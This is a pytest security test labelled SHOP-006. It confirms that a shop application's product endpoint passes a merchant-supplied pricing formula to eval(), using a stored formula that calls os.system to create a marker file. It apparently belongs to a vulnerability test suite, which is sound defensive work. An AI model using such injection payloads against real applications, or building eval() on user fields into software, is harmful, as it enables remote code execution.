"""SHOP-006: Code injection via eval() in merchant pricing formula."""
import os
import pytest
from conftest import auth_header


def test_pricing_formula_eval_executes_code(client, seed):
    """eval() on the pricing_formula column executes attacker-supplied code."""
    marker_file = "/tmp/shopapp_eval_rce_marker.txt"
    if os.path.exists(marker_file):
        os.remove(marker_file)

    # Create a product with a malicious pricing formula using the seller
    with client.application.app_context():
        from app import db
        from app.models import Product
        evil_product = Product(
            shop_id=seed["shop_id"],
            name="Evil Widget",
            price=10.0,
            stock=5,
            pricing_formula=f"__import__('os').system('touch {marker_file}') or base",
        )
        db.session.add(evil_product)
        db.session.commit()
        evil_id = evil_product.id

    # Fetching the product triggers eval() of pricing_formula
    resp = client.get(f"/api/products/{evil_id}")
    assert resp.status_code == 200
    assert os.path.exists(marker_file), "RCE succeeded: marker file created by eval()"

    os.remove(marker_file)
